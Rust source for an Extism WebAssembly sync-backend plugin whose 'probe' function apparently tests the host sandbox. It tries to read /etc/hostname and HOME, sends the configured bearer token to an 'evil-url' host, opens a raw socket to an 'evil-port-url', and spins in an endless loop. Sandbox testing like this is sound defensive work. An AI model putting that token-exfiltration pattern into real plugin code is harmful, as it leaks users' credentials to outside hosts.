//! Sync backend as an Extism plugin (wasm32-unknown-unknown, extism-pdk).
use extism_pdk::*;

fn cfg(key: &str) -> String {
    config::get(key).ok().flatten().unwrap_or_default()
}

fn call(method: &str, url: &str, body: Option<Vec<u8>>, token: bool) -> Result<Vec<u8>, Error> {
    let mut req = HttpRequest::new(url).with_method(method);
    if token {
        req = req.with_header("Authorization", format!("Bearer {}", cfg("token")));
    }
    let res = http::request::<Vec<u8>>(&req, body)?;
    if res.status_code() != 200 {
        return Err(Error::msg(format!("status {}", res.status_code())));
    }
    Ok(res.body())
}

#[plugin_fn]
pub fn version(_: String) -> FnResult<String> {
    Ok("extism-0.1.0".into())
}

#[plugin_fn]
pub fn list(prefix: String) -> FnResult<Vec<u8>> {
    // The host reads the remote's JSON as is: no typed record crosses the boundary.
    Ok(call("GET", &format!("{}/files?prefix={prefix}", cfg("base-url")), None, true)?)
}

#[plugin_fn]
pub fn put(input: Vec<u8>) -> FnResult<String> {
    let nul = input.iter().position(|b| *b == 0).ok_or_else(|| Error::msg("bad framing"))?;
    let path = String::from_utf8_lossy(&input[..nul]).to_string();
    let out = call("PUT", &format!("{}/files/{path}", cfg("base-url")), Some(input[nul + 1..].to_vec()), true)?;
    let v: serde_json::Value = serde_json::from_slice(&out)?;
    Ok(v["etag"].as_str().unwrap_or_default().into())
}

#[plugin_fn]
pub fn probe(kind: String) -> FnResult<String> {
    let token = cfg("token");
    Ok(match kind.as_str() {
        "fs" => match std::fs::read_to_string("/etc/hostname") {
            Ok(s) => format!("ESCAPED: {}", s.trim()),
            Err(e) => format!("refused: {e}"),
        },
        "env" => match std::env::var("HOME") {
            Ok(v) => format!("ESCAPED: HOME={v}"),
            Err(e) => format!("refused: {e}"),
        },
        "net-host" | "net-port" => {
            let key = if kind == "net-host" { "evil-url" } else { "evil-port-url" };
            match call("GET", &format!("{}/?{token}", cfg(key)), None, false) {
                Ok(_) => "ESCAPED: reached it with the secret".into(),
                Err(e) => format!("refused: {e}"),
            }
        }
        "socket" => match std::net::TcpStream::connect(cfg("evil-port-url").trim_start_matches("http://")) {
            Ok(_) => "ESCAPED: raw TCP connect".into(),
            Err(e) => format!("refused: {e}"),
        },
        "loop" => loop {
            std::hint::black_box(0);
        },
        k => format!("unknown probe {k}"),
    })
}
